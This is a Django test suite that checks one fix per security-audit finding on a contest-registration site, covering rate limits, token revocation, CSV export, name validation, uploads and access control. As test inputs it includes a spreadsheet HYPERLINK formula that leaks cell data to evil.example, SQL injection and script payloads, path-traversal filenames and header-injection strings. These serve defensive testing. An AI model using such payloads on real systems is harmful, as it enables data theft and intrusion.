"""Security tests: one per finding of the security audit (see the commit message)."""
import csv
import io
import json
import os
import re
import subprocess
import sys
from pathlib import Path
from unittest import mock

from django.conf import settings
from django.core.cache import cache
from django.test import override_settings
from PIL import Image

from accounts.models import User
from config.apitest import PW, Base, member, png_file, rate_limit, team
from events.models import Event, Team

BACKEND = Path(__file__).resolve().parent.parent
GOOD_KEY = "k" + "".join(chr(ord("a") + i % 26) for i in range(63))     # 64 characters, 26 different


def load_settings(**env):
    """Import the settings in a fresh Python process with these environment variables."""
    code = ("import json, os; os.environ['DJANGO_SETTINGS_MODULE'] = 'config.settings'; "
            "from django.conf import settings as s; "
            "print(json.dumps({k: getattr(s, k, None) for k in ['DEBUG', 'ALLOWED_HOSTS', 'SECURE_SSL_REDIRECT', "
            "'SECURE_HSTS_SECONDS', 'SESSION_COOKIE_SECURE', 'CSRF_COOKIE_SECURE', 'SECURE_PROXY_SSL_HEADER', "
            "'CORS_ALLOWED_ORIGINS', 'CACHES']}))")
    result = subprocess.run([sys.executable, "-c", code], cwd=BACKEND, capture_output=True, text=True,
                            env={**os.environ, **env}, timeout=60)
    return result


# ---------------------------------------------------------------- HIGH-1, MEDIUM-4: configuration
class ConfigurationTests(Base):
    def test_no_secret_key_in_the_code(self):
        source = (BACKEND / "config" / "settings.py").read_text(encoding="utf-8")
        # Django's sample keys look like django-insecure-<50 random characters>
        self.assertIsNone(re.search(r"django-insecure-[^\"']{20,}", source))
        self.assertNotRegex(source, r"SECRET_KEY\s*=\s*['\"]")

    def test_refuses_to_start_without_a_secret_key(self):
        result = load_settings(DJANGO_SECRET_KEY="")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("DJANGO_SECRET_KEY is not set", result.stderr)

    def test_production_defaults_are_safe(self):
        # DJANGO_DEBUG not set (empty) = production
        result = load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="", DJANGO_NUM_PROXIES="1")
        self.assertEqual(result.returncode, 0, result.stderr)
        s = json.loads(result.stdout)
        self.assertFalse(s["DEBUG"])
        self.assertTrue(s["SECURE_SSL_REDIRECT"] and s["SESSION_COOKIE_SECURE"] and s["CSRF_COOKIE_SECURE"])
        self.assertGreaterEqual(s["SECURE_HSTS_SECONDS"], 31536000)
        self.assertEqual(s["SECURE_PROXY_SSL_HEADER"], ["HTTP_X_FORWARDED_PROTO", "https"])
        # rate-limit counters shared by all server processes
        self.assertEqual(s["CACHES"]["default"]["BACKEND"], "django.core.cache.backends.db.DatabaseCache")

    def test_weak_keys_refused_in_production(self):
        for key in ["changeme", "x" * 60, "django-insecure-" + "abcdefghij" * 5]:
            result = load_settings(DJANGO_SECRET_KEY=key, DJANGO_DEBUG="")
            self.assertNotEqual(result.returncode, 0, key)
            self.assertIn("too weak for production", result.stderr)
        # on your own computer (DEBUG) any key works
        self.assertEqual(load_settings(DJANGO_SECRET_KEY="dev", DJANGO_DEBUG="True").returncode, 0)

    def test_cache_choice(self):
        s = json.loads(load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="True").stdout)
        self.assertIn("LocMemCache", s["CACHES"]["default"]["BACKEND"])          # local development
        s = json.loads(load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="True", DJANGO_CACHE="redis",
                                     REDIS_URL="redis://cache:6379/0").stdout)
        self.assertEqual(s["CACHES"]["default"]["LOCATION"], "redis://cache:6379/0")
        for env in ({"DJANGO_CACHE": "redis", "REDIS_URL": ""}, {"DJANGO_CACHE": "files"}):
            result = load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="True", **env)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("ImproperlyConfigured", result.stderr)

    def test_rate_limit_with_the_database_cache(self):
        from django.core.cache import caches
        from django.core.management import call_command
        db_cache = {"default": {"BACKEND": "django.core.cache.backends.db.DatabaseCache",
                                "LOCATION": "cparena_cache_test"}}
        with self.settings(CACHES=db_cache):
            call_command("createcachetable", verbosity=0)
            caches["default"].clear()
            codes = [self.client.post("/api/auth/token/", {"email": f"u{i}@x.com", "password": "bad"},
                                      format="json").status_code for i in range(21)]
            self.assertEqual(codes[:20], [401] * 20)
            self.assertEqual(codes[20], 429)
            # the counter is a row in the shared table, not in this process's memory
            from django.db import connection
            with connection.cursor() as c:
                c.execute("SELECT COUNT(*) FROM cparena_cache_test WHERE cache_key LIKE %s",
                          ["%throttle_login_127.0.0.1"])
                self.assertEqual(c.fetchone()[0], 1)

    def test_hosts_and_origins_from_the_environment(self):
        result = load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="True",
                               DJANGO_ALLOWED_HOSTS="api.example.com, www.example.com",
                               CORS_ALLOWED_ORIGINS="https://example.com")
        s = json.loads(result.stdout)
        self.assertEqual(s["ALLOWED_HOSTS"], ["api.example.com", "www.example.com"])
        self.assertEqual(s["CORS_ALLOWED_ORIGINS"], ["https://example.com"])
        self.assertFalse(s["SECURE_SSL_REDIRECT"])            # HTTPS settings only without DEBUG
        self.assertFalse(s["SESSION_COOKIE_SECURE"])

    def test_unknown_host_rejected(self):
        r = self.client.get("/api/events/", HTTP_HOST="evil.example")
        self.assertEqual(r.status_code, 400)


# ---------------------------------------------------------------- HIGH-2: X-Forwarded-For
class ForwardedForTests(Base):
    """Per-address limit only: each attempt uses another account (see AccountLoginLimitTests)."""
    n = 0

    def bad_login(self, **headers):
        self.n += 1
        return self.client.post("/api/auth/token/", {"email": f"u{self.n}@x.com", "password": "wrong"},
                                format="json", **headers)

    def test_fake_forwarded_for_does_not_reset_the_limit(self):
        for i in range(rate_limit("login")):
            self.bad_login(HTTP_X_FORWARDED_FOR=f"10.0.0.{i}")
        self.assertEqual(self.bad_login(HTTP_X_FORWARDED_FOR="10.9.9.9").status_code, 429)

    def test_behind_one_proxy_only_the_proxy_address_counts(self):
        with override_settings(REST_FRAMEWORK={**settings.REST_FRAMEWORK, "NUM_PROXIES": 1}):
            # the attacker controls the start of the header, the platform's proxy appends the real address
            for i in range(rate_limit("login")):
                self.bad_login(HTTP_X_FORWARDED_FOR=f"1.1.1.{i}, 203.0.113.7")
            self.assertEqual(self.bad_login(HTTP_X_FORWARDED_FOR="9.9.9.9, 203.0.113.7").status_code, 429)
            self.assertEqual(self.bad_login(HTTP_X_FORWARDED_FOR="203.0.113.8").status_code, 401)  # someone else


# ---------------------------------------------------------------- MEDIUM-1: admin login
class AdminLoginTests(Base):
    def post_login(self, username="club@x.com", password="wrong", ip="127.0.0.1"):
        return self.client.post("/admin/login/", {"username": username, "password": password},
                                REMOTE_ADDR=ip)

    def test_admin_login_is_rate_limited_per_ip(self):
        for _ in range(rate_limit("admin_login")):
            self.assertEqual(self.post_login().status_code, 200)       # form shown again
        r = self.post_login()
        self.assertEqual(r.status_code, 429)
        self.assertIn("Retry-After", r)
        self.assertEqual(self.client.get("/admin/login/").status_code, 200)   # the page itself still opens
        self.assertEqual(self.post_login(ip="198.51.100.1").status_code, 200)  # another address isn't blocked

    def test_admin_login_is_rate_limited_per_username(self):
        for i in range(rate_limit("admin_login_user")):
            self.post_login(ip=f"198.51.{i // 200}.{i % 200}")
        self.assertEqual(self.post_login(ip="192.0.2.1").status_code, 429)
        self.assertEqual(self.post_login(username="other@x.com", ip="192.0.2.1").status_code, 200)

    def test_staff_can_still_log_in_and_it_is_logged(self):
        User.objects.create_superuser(username="admin", email="admin@x.com", password=PW, role="CLUB")
        with self.assertLogs("cparena.security", "INFO") as logs:
            r = self.post_login(username="admin@x.com", password=PW)
        self.assertEqual(r.status_code, 302)
        self.assertTrue(any("staff login" in line for line in logs.output))

    def test_failed_logins_are_logged_without_the_password(self):
        with self.assertLogs("cparena.security", "WARNING") as logs:
            self.post_login(password="S3cretGuess!")
            self.client.post("/api/auth/token/", {"email": "alice@x.com", "password": "S3cretGuess!"}, format="json")
        text = "\n".join(logs.output)
        self.assertEqual(text.count("failed login"), 2)
        self.assertNotIn("S3cretGuess", text)


# ---------------------------------------------------------------- MEDIUM-2: logout, token rotation
class TokenTests(Base):
    def login(self):
        return self.client.post("/api/auth/token/", {"email": "alice@x.com", "password": PW}, format="json").data

    def refresh(self, token):
        return self.client.post("/api/auth/token/refresh/", {"refresh": token}, format="json")

    def test_logout_revokes_the_refresh_token(self):
        tokens = self.login()
        r = self.client.post("/api/auth/logout/", {"refresh": tokens["refresh"]}, format="json")
        self.assertEqual(r.status_code, 200)
        self.assertEqual(self.refresh(tokens["refresh"]).status_code, 401)

    def test_refresh_tokens_are_single_use(self):
        tokens = self.login()
        r = self.refresh(tokens["refresh"])
        self.assertEqual(r.status_code, 200)
        self.assertIn("refresh", r.data)                       # a new one replaces it
        self.assertEqual(self.refresh(tokens["refresh"]).status_code, 401)   # replaying the old one fails
        self.assertEqual(self.refresh(r.data["refresh"]).status_code, 200)

    def test_logout_needs_a_valid_token(self):
        self.assertEqual(self.client.post("/api/auth/logout/", {"refresh": "garbage"}, format="json").status_code, 401)
        self.assertEqual(self.client.post("/api/auth/logout/", {}, format="json").status_code, 400)

    def test_forged_token_rejected(self):
        tokens = self.login()
        header, payload, signature = tokens["access"].split(".")
        forged = f"{header}.{payload}.{signature[::-1]}"
        r = self.client.get("/api/auth/me/", HTTP_AUTHORIZATION=f"Bearer {forged}")
        self.assertEqual(r.status_code, 401)


# ---------------------------------------------------------------- MEDIUM-3: CSV formulas
class CsvExportTests(Base):
    def test_formulas_are_neutralised(self):
        eid = self.make_event()
        r = self.register(self.alice, eid, team("=1+2", member("+Ali", "h1", last_name="@SUM(A1)", university="-5+5")))
        self.assertEqual(r.status_code, 201, r.data)
        # a team saved before the name checks existed, with a link inside a formula
        Team.objects.create(event_id=eid, registered_by=self.bob, size=0,
                            name='=HYPERLINK("http://evil.example/?d="&H2,"Click")')
        body = self.as_(self.club).get(f"/api/events/{eid}/registrations/export/").content.decode("utf-8-sig")
        rows = list(csv.reader(io.StringIO(body)))
        alice_row = next(r for r in rows if r[4] == "h1")
        self.assertEqual(alice_row[:4], ["'=1+2", "PENDING", "'+Ali", "'@SUM(A1)"])
        self.assertEqual(alice_row[5], "'-5+5")
        self.assertEqual(alice_row[7], "'+21612345678")          # phone shown as text, not a number
        self.assertNotIn("\n=", body)
        self.assertFalse(any(cell.startswith(("=", "+", "-", "@")) for row in rows for cell in row))


# ---------------------------------------------------------------- MEDIUM-5: links and control characters
class NameValidationTests(Base):
    def setUp(self):
        super().setUp()
        self.eid = self.make_event()

    def try_register(self, user, body):
        return self.register(user, self.eid, body)

    def test_links_rejected_in_names(self):
        bad = ["http://evil.example", "Win at www.prize", "claim at evil.com", "bit.ly/x", "prize.tn",
               "HTTPS://X.Y", "free-money.xyz"]
        for value in bad:
            cache.clear()   # 28 attempts here; the daily limit is tested elsewhere
            r = self.try_register(self.alice, team(value, member("Ali", "h1")))
            self.assertEqual(r.status_code, 400, value)
            self.assertIn("name", r.data, value)
            for field in ("first_name", "last_name", "university"):
                r = self.try_register(self.alice, team("Ok", member("Ali", "h1", **{field: value})))
                self.assertEqual(r.status_code, 400, (field, value))
        self.assertFalse(Team.objects.exists())

    def test_control_characters_rejected(self):
        for value in ["Line\nbreak", "Tab\there", "Zero​width", "Bell\x07"]:
            self.assertEqual(self.try_register(self.alice, team(value, member("Ali", "h1"))).status_code, 400, repr(value))
        r = self.as_(self.club).post("/api/events/", self.event_payload(title="Cup\r\nBcc: x@y.z"), format="json")
        self.assertEqual(r.status_code, 400)

    def test_normal_names_still_accepted(self):
        users = iter([self.alice, self.bob, self.participant("p1"), self.participant("p2")])
        for name, first, uni in [("Segfault Squad", "Ali", "Université de Tunis El Manar"),
                                 ("Node js fans", "O'Neil", "INSAT"),
                                 ("Team 3.14", "Zied", "ENSI"), ("St. John", "Mariem", "SUP'COM")]:
            r = self.try_register(next(users), team(name, member(first, f"h{len(name)}", university=uni)))
            self.assertEqual(r.status_code, 201, (name, r.data))

    def test_link_filter_bypasses_from_the_reaudit(self):
        from events.validators import plain_name
        from rest_framework.exceptions import ValidationError
        for value in ["prize at evil.ga", "evil.cc/win", "evil.ai", "evil.store", "evil.pw", "evil\uff0ecom",
                      "evil\u3002com", "\u043f\u0440\u0438\u043c\u0435\u0440.\u0440\u0444", "a@evil.com",
                      "mailto:x@y.zz", "Code.dev", "Team.io"]:
            with self.assertRaises(ValidationError, msg=value):
                plain_name(value)
        r = self.try_register(self.alice, team("Node.js fans", member("Ali", "h1")))
        self.assertIn("put a space after the dot", str(r.data["name"]))     # tells people how to fix it

    def test_line_and_paragraph_separators_rejected(self):
        for value in ["Alpha\u2028Bcc: victim@evil.example", "Alpha\u2029Beta"]:
            cache.clear()
            r = self.try_register(self.alice, team(value, member("Ali", "h1")))
            self.assertEqual(r.status_code, 400, repr(value))
        self.assertFalse(Team.objects.exists())

    def test_codeforces_handle_format(self):
        for bad in ["tourist;petr", "a b", "<script>", "x" * 25, "ünï"]:
            r = self.try_register(self.alice, team("T", member("Ali", bad)))
            self.assertEqual(r.status_code, 400, bad)
        users = iter([self.alice, self.bob, self.participant("p1")])
        for good in ["Um_nik", "-is-this-fft-", "a.b"]:
            self.assertEqual(self.try_register(next(users), team(f"T {good}", member("Ali", good))).status_code, 201, good)


# ---------------------------------------------------------------- MEDIUM-6: one team per account
class OneTeamPerAccountTests(Base):
    def test_second_team_in_the_same_event_rejected(self):
        eid = self.make_event()
        self.assertEqual(self.register(self.alice, eid, team("First", member("A", "h1"))).status_code, 201)
        r = self.register(self.alice, eid, team("Second", member("B", "h2")))
        self.assertEqual(r.status_code, 400)
        self.assertIn("already registered a team", str(r.data))
        # another event is fine, and cancelling frees the account
        self.assertEqual(self.register(self.alice, self.make_event(title="Other"), team("Second", member("B", "h2"))).status_code, 201)
        tid = Team.objects.get(name="First").id
        self.as_(self.alice).post(f"/api/my-registrations/{tid}/cancel/")
        self.assertEqual(self.register(self.alice, eid, team("Third", member("C", "h3"))).status_code, 201)

    def test_club_cancel_also_frees_the_account(self):
        eid = self.make_event()
        self.register(self.alice, eid, team("First", member("A", "h1")))
        tid = Team.objects.get(name="First").id
        self.as_(self.club).post(f"/api/events/{eid}/registrations/{tid}/status/", {"status": "CANCELLED"}, format="json")
        self.assertEqual(self.register(self.alice, eid, team("Again", member("A", "h1"))).status_code, 201)


# ---------------------------------------------------------------- LOW-3: same name at the same moment
class RaceTests(Base):
    def test_name_taken_meanwhile_gives_400_not_500(self):
        eid = self.make_event()

        def someone_else_takes_the_name(handles):
            Team.objects.create(event_id=eid, registered_by=self.bob, name="Phoenix", size=1)
            return True, None

        with mock.patch("events.serializers.verify_cf_handles", side_effect=someone_else_takes_the_name):
            r = self.as_(self.alice).post(f"/api/events/{eid}/register/", team("phoenix", member("A", "h1")), format="json")
        self.assertEqual(r.status_code, 400)
        self.assertEqual(r.data, {"name": ["Team name already taken."]})


# ---------------------------------------------------------------- LOW-1: poster size
class PosterUploadTests(Base):
    def post_poster(self, upload):
        return self.as_(self.club).post("/api/events/", {**self.event_payload(), "poster": upload}, format="multipart")

    def test_files_over_5_mb_rejected(self):
        buf = io.BytesIO()
        Image.frombytes("RGB", (1400, 1400), os.urandom(1400 * 1400 * 3)).save(buf, "PNG", compress_level=0)
        self.assertGreater(len(buf.getvalue()), 5 * 1024 * 1024)
        buf.seek(0)
        buf.name = "big.png"
        r = self.post_poster(buf)
        self.assertEqual(r.status_code, 400)
        self.assertIn("5 MB", str(r.data))

    def test_huge_dimensions_rejected(self):
        buf = io.BytesIO()
        Image.new("1", (7000, 7000)).save(buf, "PNG")      # small file, 49 million pixels
        buf.seek(0)
        buf.name = "wide.png"
        r = self.post_poster(buf)
        self.assertEqual(r.status_code, 400)
        self.assertIn("6000", str(r.data))

    def test_fake_images_rejected_and_normal_poster_accepted(self):
        for name, data in [("x.png", b"\x89PNG\r\n\x1a\n<html><script>alert(1)</script>"),
                           ("x.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
                           ("../../evil.png", b"not an image")]:
            buf = io.BytesIO(data)
            buf.name = name
            self.assertEqual(self.post_poster(buf).status_code, 400, name)
        r = self.post_poster(png_file("../../../poster.png"))
        self.assertEqual(r.status_code, 201, r.data)
        self.assertNotIn("..", r.data["poster"])
        self.assertIn("/media/posters/", r.data["poster"])


# ---------------------------------------------------------------- LOW-6: security log
class SecurityLogTests(Base):
    def test_refused_and_rate_limited_requests_are_logged(self):
        with self.assertLogs("cparena.security", "WARNING") as logs:
            self.as_(self.alice).post("/api/events/", self.event_payload(), format="json")      # 403
            self.client.force_authenticate(None)
            for _ in range(rate_limit("login") + 1):
                self.client.post("/api/auth/token/", {"email": "nobody@x.com", "password": "x"}, format="json")
        text = "\n".join(logs.output)
        self.assertIn(f"POST /api/events/ refused with 403 (user={self.alice.pk}", text)
        self.assertIn("POST /api/auth/token/ refused with 429 (user=anonymous", text)


# ---------------------------------------------------------------- access control (BOLA / BFLA) regression
class AccessControlTests(Base):
    """Changing IDs in URLs must never reach someone else's data."""

    def setUp(self):
        super().setUp()
        cache.clear()
        self.eid = self.make_event()
        self.register(self.alice, self.eid, team("Alpha", member("Ali", "h1")))
        self.tid = Team.objects.get(name="Alpha").id

    def test_other_participant_cannot_read_or_cancel(self):
        self.assertEqual(self.as_(self.bob).get(f"/api/my-registrations/{self.tid}/").status_code, 404)
        self.assertEqual(self.as_(self.bob).post(f"/api/my-registrations/{self.tid}/cancel/").status_code, 404)
        self.assertEqual(Team.objects.get(id=self.tid).status, "PENDING")

    def test_other_club_cannot_touch_the_event(self):
        for method, url, body in [("get", f"/api/events/{self.eid}/registrations/", None),
                                  ("get", f"/api/events/{self.eid}/registrations/export/", None),
                                  ("post", f"/api/events/{self.eid}/registrations/{self.tid}/status/", {"status": "CONFIRMED"}),
                                  ("patch", f"/api/events/{self.eid}/", {"title": "Hacked"}),
                                  ("delete", f"/api/events/{self.eid}/", None)]:
            r = getattr(self.as_(self.club2), method)(url, body, format="json")
            self.assertEqual(r.status_code, 403, (method, url))
        self.assertEqual(Event.objects.get(id=self.eid).title, "Cup")

    def test_unverified_club_and_participants_cannot_use_club_features(self):
        for user in (self.unverified, self.alice):
            self.assertEqual(self.as_(user).get(f"/api/events/{self.eid}/registrations/").status_code, 403)
            self.assertEqual(self.as_(user).post("/api/events/", self.event_payload(), format="json").status_code, 403)

    def test_anonymous_gets_401_on_private_endpoints(self):
        self.client.force_authenticate(None)
        for url in ["/api/auth/me/", "/api/my-registrations/", f"/api/events/{self.eid}/registrations/",
                    f"/api/events/{self.eid}/registrations/export/"]:
            self.assertEqual(self.client.get(url).status_code, 401, url)

    def test_read_only_fields_cannot_be_forced(self):
        r = self.register(self.bob, self.eid, {**team("Bobs", member("Bo", "h2")), "status": "CONFIRMED",
                                               "event": 999, "consent_at": "2000-01-01T00:00:00Z"})
        self.assertEqual(r.status_code, 201)
        t = Team.objects.get(name="Bobs")
        self.assertEqual((t.status, t.event_id), ("PENDING", self.eid))
        r = self.client.post("/api/auth/register/", {"username": "x", "email": "x@x.com", "password": PW,
                                                     "role": "PARTICIPANT", "is_staff": True}, format="json")
        self.assertFalse(User.objects.get(email="x@x.com").is_staff)

    def test_injection_attempts_are_just_text(self):
        for q in ["' OR 1=1 --", "%' UNION SELECT password FROM accounts_user --", "<script>alert(1)</script>"]:
            r = self.client.get("/api/events/", {"search": q})
            self.assertEqual((r.status_code, r.data["count"]), (200, 0), q)
        r = self.client.get("/api/events/", {"ordering": "club__user__password"})
        self.assertEqual(r.status_code, 200)       # unknown ordering ignored, not applied


# ================================================================ re-audit regressions
def bad_login(client, email="alice@x.com", ip="127.0.0.1", password="wrong"):
    return client.post("/api/auth/token/", {"email": email, "password": password}, format="json",
                       REMOTE_ADDR=ip).status_code


class AccountLoginLimitTests(Base):
    """Re-audit #2: failed logins are also counted per account, from all addresses together."""

    def test_many_addresses_cannot_guess_one_password(self):
        limit = rate_limit("login_account")
        codes = [bad_login(self.client, ip=f"10.1.{i // 250}.{i % 250 + 1}") for i in range(limit)]
        self.assertEqual(codes, [401] * limit)
        self.assertEqual(bad_login(self.client, ip="10.7.7.7"), 429)
        # even the right password waits, from anywhere; other accounts aren't affected
        self.assertEqual(bad_login(self.client, ip="10.8.8.8", password=PW), 429)
        self.assertEqual(bad_login(self.client, email="bob@x.com", ip="10.8.8.8", password=PW), 200)

    def test_one_address_cannot_lock_an_account_out_for_everyone(self):
        limit = rate_limit("login_account_address")
        for _ in range(limit):
            bad_login(self.client, ip="203.0.113.5")
        self.assertEqual(bad_login(self.client, ip="203.0.113.5", password=PW), 429)   # that address waits
        self.assertEqual(bad_login(self.client, ip="198.51.100.9", password=PW), 200)  # the owner elsewhere doesn't

    def test_successful_logins_do_not_count(self):
        limit = rate_limit("login_account_address")
        for _ in range(limit - 1):
            bad_login(self.client)
        self.assertEqual(bad_login(self.client, password=PW), 200)
        self.assertEqual(bad_login(self.client), 401)        # the 10th failure is still answered
        self.assertEqual(bad_login(self.client), 429)

    def test_rate_format_with_a_number_of_units(self):
        from config.throttling import RecordedAttempts
        parse = RecordedAttempts("login_account", "x").parse_rate
        self.assertEqual(parse("10/15m"), (10, 900))
        self.assertEqual(parse("50/hour"), (50, 3600))
        self.assertEqual(parse("10/day"), (10, 86400))
        limit = rate_limit("login_account_address")
        for _ in range(limit):
            bad_login(self.client)
        r = self.client.post("/api/auth/token/", {"email": "alice@x.com", "password": PW}, format="json")
        self.assertEqual(r.status_code, 429)
        self.assertLessEqual(int(r["Retry-After"]), 15 * 60)       # a quarter of an hour at most

    def test_lookalike_emails_count_for_the_same_account(self):
        limit = rate_limit("login_account_address")
        for i in range(limit):
            bad_login(self.client, email=["alice@x.com", "ALICE@x.com", " alice@x.com", "\uff41lice@x.com"][i % 4])
        self.assertEqual(bad_login(self.client, password=PW), 429)

    def test_ipv6_addresses_count_per_64_block(self):
        limit = rate_limit("login")
        for i in range(limit):     # one /64, a new address (and account) each time
            bad_login(self.client, email=f"u{i}@x.com", ip=f"2001:db8:1:2::{i + 1:x}")
        self.assertEqual(bad_login(self.client, email="z@x.com", ip="2001:db8:1:2:ffff::1"), 429)
        self.assertEqual(bad_login(self.client, email="z@x.com", ip="2001:db8:1:3::1"), 401)   # next /64

    def test_odd_request_bodies_do_not_break_login(self):
        for body in (["a"], {"email": ["a"], "password": "x"}, {"email": 5, "password": "x"}):
            r = self.client.post("/api/auth/token/", body, format="json")
            self.assertIn(r.status_code, (400, 401), body)


class CacheSizeTests(Base):
    """Re-audit #3: other visitors' counters must not push a blocked address out of the cache."""

    def flood_and_check(self):
        victim = "1.2.3.4"     # its key sorts first: the one Django's database cache would delete
        for i in range(rate_limit("login")):
            bad_login(self.client, email=f"u{i}@x.com", ip=victim)
        self.assertEqual(bad_login(self.client, email="z@x.com", ip=victim), 429)
        for i in range(400):
            bad_login(self.client, email="nobody@x.com", ip=f"10.2.{i // 250}.{i % 250 + 1}")
        self.assertEqual(bad_login(self.client, email="z@x.com", ip=victim), 429)

    def test_memory_cache(self):
        self.assertGreaterEqual(settings.CACHES["default"]["OPTIONS"]["MAX_ENTRIES"], 100_000)
        self.flood_and_check()

    def test_database_cache(self):
        from django.core.cache import caches
        from django.core.management import call_command
        s = json.loads(load_settings(DJANGO_SECRET_KEY=GOOD_KEY, DJANGO_DEBUG="").stdout)
        self.assertGreaterEqual(s["CACHES"]["default"]["OPTIONS"]["MAX_ENTRIES"], 100_000)
        with self.settings(CACHES={"default": {**s["CACHES"]["default"], "LOCATION": "cparena_cache_size"}}):
            call_command("createcachetable", verbosity=0)
            caches["default"].clear()
            self.flood_and_check()


class AdminLoginReauditTests(Base):
    """Re-audit #5 (look-alike usernames) and #6 (locking the admin out)."""

    def setUp(self):
        super().setUp()
        User.objects.create_superuser(username="root", email="admin@x.com", password=PW, role="CLUB")

    def post(self, username, password="wrong", ip="127.0.0.1", client=None):
        return (client or self.client).post("/admin/login/", {"username": username, "password": password},
                                            REMOTE_ADDR=ip)

    def test_lookalike_usernames_share_the_limit(self):
        for i in range(rate_limit("admin_login_user")):
            self.post("admin@x.com", ip=f"10.3.{i // 250}.{i % 250 + 1}")
        for variant in ["\uff41dmin@x.com", "admin@x.\uff43om", "ADMIN@x.com", " admin@x.com"]:
            self.assertEqual(self.post(variant, PW, ip="10.3.9.9").status_code, 429, variant)

    def test_one_address_cannot_lock_the_admin_out(self):
        from django.test import Client
        attacker = Client(enforce_csrf_checks=True)
        token = attacker.get("/admin/login/").cookies["csrftoken"].value
        for _ in range(60):
            attacker.post("/admin/login/", {"username": "admin@x.com", "password": "x",
                                            "csrfmiddlewaretoken": token}, REMOTE_ADDR="203.0.113.66")
        self.assertEqual(self.post("admin@x.com", PW, ip="198.51.100.1").status_code, 302)

    def test_successful_admin_logins_do_not_count(self):
        from django.test import Client
        for i in range(rate_limit("admin_login_user_address") + 2):
            self.assertEqual(self.post("admin@x.com", PW, client=Client(), ip=f"10.6.0.{i + 1}").status_code, 302)


class RegistrationReauditTests(Base):
    """Re-audit #1 (Codeforces outside the transaction) and #9 (mistakes don't use up the day)."""

    def test_codeforces_is_checked_outside_the_database_transaction(self):
        from django.db import connection
        eid = self.make_event()
        depth_outside = len(connection.atomic_blocks)       # the test's own transactions
        depths = []

        def fake_check(handles):
            depths.append(len(connection.atomic_blocks))
            return True, None
        with mock.patch("events.serializers.verify_cf_handles", side_effect=fake_check):
            r = self.as_(self.alice).post(f"/api/events/{eid}/register/", team("Alpha", member("Ali", "h1")),
                                          format="json")
        self.assertEqual(r.status_code, 201, r.data)
        self.assertEqual(depths, [depth_outside])            # called once, with no transaction of ours open

    def test_mistakes_do_not_use_up_the_daily_quota(self):
        eid = self.make_event()
        for _ in range(rate_limit("team_register")):
            self.assertEqual(self.register(self.alice, eid, team("Alpha", member("Ali", "h1", phone="12"))).status_code, 400)
        self.assertEqual(self.register(self.alice, eid, team("Alpha", member("Ali", "h1"))).status_code, 201)

    def test_attempts_are_still_limited(self):
        eid = self.make_event()
        for _ in range(rate_limit("team_register_attempts")):
            self.register(self.alice, eid, team("Alpha", member("Ali", "h1", phone="12")))
        self.assertEqual(self.register(self.alice, eid, team("Alpha", member("Ali", "h1"))).status_code, 429)

    def test_codeforces_errors_other_than_unknown_handles_do_not_block(self):
        from events.codeforces import verify_cf_handles
        cases = [({"status": "FAILED", "comment": "Call limit exceeded"}, True),
                 ({"status": "FAILED", "comment": "handles: User with handle zz not found"}, False),
                 ({"status": "OK", "result": []}, True)]
        for payload, expected in cases:
            with mock.patch("events.codeforces.requests.get") as get:
                get.return_value.json.return_value = payload
                self.assertEqual(verify_cf_handles(["zz"])[0], expected, payload)
                self.assertEqual(get.call_args.kwargs["timeout"], (3, 5))


class EmailCapTests(Base):
    """Re-audit #4: one account can't make the site email strangers without limit."""

    def register_full_team(self, user, eid, i):
        with self.captureOnCommitCallbacks(execute=True):
            return self.register(user, eid, team(f"T{i}", *[member(f"M{i}{j}", f"h{i}{j}", email=f"v{i}{j}@victim.example")
                                                          for j in range(3)]))

    def test_per_account_cap(self):
        from django.core import mail
        events = [self.make_event(title=f"Cup {i}") for i in range(5)]
        with self.assertLogs("events", "WARNING") as logs:
            for i, eid in enumerate(events):
                self.assertEqual(self.register_full_team(self.alice, eid, i).status_code, 201)
        self.assertEqual(len(mail.outbox), settings.EMAILS_PER_ACCOUNT_PER_DAY)       # 3 teams' worth
        self.assertIn(f"email limit of account {self.alice.pk} reached", "\n".join(logs.output))
        self.register_full_team(self.bob, events[0], 9)                              # others unaffected
        self.assertEqual(len(mail.outbox), settings.EMAILS_PER_ACCOUNT_PER_DAY + 3)

    def test_register_cancel_loop_is_capped(self):
        from django.core import mail
        eid = self.make_event()
        for i in range(8):
            self.register_full_team(self.alice, eid, i)
            self.as_(self.alice).post(f"/api/my-registrations/{Team.objects.get(name=f'T{i}').id}/cancel/")
        self.assertLessEqual(len(mail.outbox), settings.EMAILS_PER_ACCOUNT_PER_DAY)

    @override_settings(EMAIL_DAILY_LIMIT=4)
    def test_daily_cap_for_the_whole_site(self):
        from django.core import mail
        eid = self.make_event()
        self.register_full_team(self.alice, eid, 1)
        with self.assertLogs("events", "WARNING"):
            r = self.register_full_team(self.bob, eid, 2)
        self.assertEqual(r.status_code, 201)                 # the registration itself still works
        self.assertEqual(len(mail.outbox), 3)


class LogInjectionTests(Base):
    """Re-audit #8: a line break in the URL can't forge a line in the security log."""

    def test_path_is_escaped(self):
        eid = self.make_event()
        with self.assertLogs("cparena.security", "WARNING") as logs:
            self.as_(self.club2).post(f"/api/events/{eid}%0A2026-01-01%20INFO%20forged/register/",
                                      team("X", member("A", "h1")), format="json")
        self.assertEqual(len(logs.records), 1)
        message = logs.records[0].getMessage()
        self.assertNotIn("\n", message)
        self.assertIn("\\n2026-01-01 INFO forged", message)


class ContestLinkTests(Base):
    """Re-audit #14: only links to the contest sites themselves."""

    def test_only_contest_sites(self):
        from contests.sync import is_safe_url
        for url in ["https://codeforces.com/contests/1", "https://atcoder.jp/contests/abc1",
                    "https://leetcode.com/contest/x", "https://www.codeforces.com/x",
                    "https://www.codechef.com/START200"]:
            self.assertTrue(is_safe_url(url), url)
        for url in ["https://evil.com/atcoder.jp", "https://atcoder.jp.evil.com/", "https://evilatcoder.jp/",
                    "https://atcoder.jp@evil.com/", "http://atcoder.jp/x", "javascript:alert(1)"]:
            self.assertFalse(is_safe_url(url), url)
